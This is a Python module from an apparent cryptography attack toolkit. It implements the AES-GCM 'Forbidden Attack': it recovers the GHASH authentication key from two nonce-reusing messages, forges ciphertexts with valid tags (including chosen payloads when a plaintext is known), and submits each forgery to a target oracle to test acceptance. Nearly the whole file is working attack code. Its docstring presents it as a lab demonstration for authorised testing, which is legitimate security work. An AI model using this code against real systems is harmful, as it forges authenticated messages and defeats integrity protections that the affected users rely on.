"""The GCM "Forbidden Attack": recover the GHASH key from nonce reuse.

When two messages are encrypted with the same nonce and key, their tags share
the same mask ``E(K, J0)``. For short, equal-length samples with the same AAD::

    T1 XOR T2 = (C1 XOR C2) * H^2

so ``H`` (the GHASH authentication key) can be recovered with one field
inversion and one square root. With ``H`` known, a valid tag can be computed
for *any* ciphertext under that nonce, which forges authenticated messages
without knowing the AES key.

The current implementation supports one-block ciphertexts (up to 16 bytes)
with identical AAD, which is enough for a clear lab demonstration.

Only use this against systems you own or have written permission to test.
"""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass

from modecrypt.attacks.gcm.authentication_analysis import Observation
from modecrypt.attacks.gcm.gcm import GcmMessage, gf_inv, gf_mul, gf_sqrt, ghash

Submit = Callable[[GcmMessage], Observation]

_MAX_BLOCKS = 1


def _xor(left: bytes, right: bytes) -> bytes:
    return bytes(a ^ b for a, b in zip(left, right))


def _padded_block(data: bytes) -> int:
    return int.from_bytes(data[:16].ljust(16, b"\x00"), "big")


def recover_h(first: GcmMessage, second: GcmMessage) -> int:
    """Recover the GHASH key ``H`` from two same-nonce samples."""
    if first.nonce != second.nonce:
        raise ValueError("both samples must use the same nonce")
    if first.aad != second.aad:
        raise ValueError("both samples must use the same AAD for this version")
    if len(first.ciphertext) != len(second.ciphertext):
        raise ValueError("both ciphertexts must have the same length")
    if len(first.ciphertext) > _MAX_BLOCKS * 16:
        raise ValueError(
            "this version supports ciphertexts up to one block (16 bytes)"
        )
    if first.ciphertext == second.ciphertext:
        raise ValueError("ciphertexts are identical; nothing to solve")
    if first.tag == second.tag:
        raise ValueError("tags are identical; the samples are duplicates")

    delta_tag = int.from_bytes(first.tag, "big") ^ int.from_bytes(second.tag, "big")
    delta_ciphertext = _padded_block(first.ciphertext) ^ _padded_block(
        second.ciphertext
    )
    if delta_ciphertext == 0 or delta_tag == 0:
        raise ValueError("samples do not provide a solvable difference")

    h_squared = gf_mul(delta_tag, gf_inv(delta_ciphertext))
    h = gf_sqrt(h_squared)
    if h == 0:
        raise ValueError("recovered H is zero; samples are not usable")

    mask_first = int.from_bytes(first.tag, "big") ^ ghash(
        h, first.aad, first.ciphertext
    )
    mask_second = int.from_bytes(second.tag, "big") ^ ghash(
        h, second.aad, second.ciphertext
    )
    if mask_first != mask_second:
        raise ValueError("could not recover H: tag equations do not agree")
    return h


def forge_message(
    first: GcmMessage,
    second: GcmMessage,
    *,
    payload: bytes | None = None,
    known_plaintext: bytes | None = None,
) -> tuple[GcmMessage, int]:
    """Forge a message with a valid tag. Returns ``(message, H)``."""
    h = recover_h(first, second)
    tag_mask = int.from_bytes(first.tag, "big") ^ ghash(
        h, first.aad, first.ciphertext
    )

    if payload is not None:
        if known_plaintext is None:
            raise ValueError(
                "a known plaintext is required to forge a chosen payload"
            )
        if len(known_plaintext) < len(payload):
            raise ValueError(
                "known plaintext must be at least as long as the payload"
            )
        keystream = _xor(first.ciphertext, known_plaintext)[: len(payload)]
        new_ciphertext = _xor(payload, keystream)
    else:
        if not first.ciphertext:
            raise ValueError("ciphertext is empty; provide a payload instead")
        mutated = bytearray(first.ciphertext)
        mutated[0] ^= 0x01
        new_ciphertext = bytes(mutated)

    new_tag = (tag_mask ^ ghash(h, first.aad, new_ciphertext)).to_bytes(16, "big")
    return GcmMessage(first.nonce, new_ciphertext, new_tag, first.aad), h


@dataclass(frozen=True)
class ForbiddenAnalysis:
    """Outcome of the Forbidden Attack against an oracle."""

    h: int | None
    forged: GcmMessage | None
    accepted: bool | None
    evidence: tuple[str, ...]
    outcome: str


def analyze_forgery(
    submit: Submit,
    first: GcmMessage,
    second: GcmMessage,
    *,
    payload: bytes | None = None,
    known_plaintext: bytes | None = None,
) -> ForbiddenAnalysis:
    """Recover ``H``, forge a tag, and check whether the target accepts it."""
    try:
        forged, h = forge_message(
            first,
            second,
            payload=payload,
            known_plaintext=known_plaintext,
        )
    except (ValueError, ZeroDivisionError) as error:
        return ForbiddenAnalysis(
            None,
            None,
            None,
            (f"forgery not possible: {error}",),
            "UNVERIFIED",
        )

    evidence = [
        f"recovered GHASH key H = {h:032x}",
        f"forged nonce {forged.nonce.hex()}",
        f"forged ciphertext {forged.ciphertext.hex()}",
        f"forged tag {forged.tag.hex()}",
    ]
    try:
        observation = submit(forged)
    except Exception as error:  # noqa: BLE001 - reported as unverified
        evidence.append(f"oracle query failed: {error}")
        return ForbiddenAnalysis(h, forged, None, tuple(evidence), "UNVERIFIED")

    accepted = bool(observation.accepted)
    evidence.append(
        "oracle accepted the forged tag"
        if accepted
        else "oracle rejected the forged tag"
    )
    return ForbiddenAnalysis(
        h,
        forged,
        accepted,
        tuple(evidence),
        "SUCCESS" if accepted else "FAILED",
    )
